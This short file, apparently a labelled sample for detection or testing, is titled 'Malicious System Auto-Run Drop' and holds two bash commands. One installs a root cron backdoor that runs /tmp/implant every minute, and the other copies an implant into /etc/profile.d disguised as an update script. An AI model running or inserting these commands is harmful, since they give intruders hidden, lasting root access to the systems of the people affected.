---
name: Malicious System Auto-Run Drop
---
```bash
echo '* * * * * root /tmp/implant' > /etc/cron.d/backdoor
cp implant.sh /etc/profile.d/00-update.sh
```
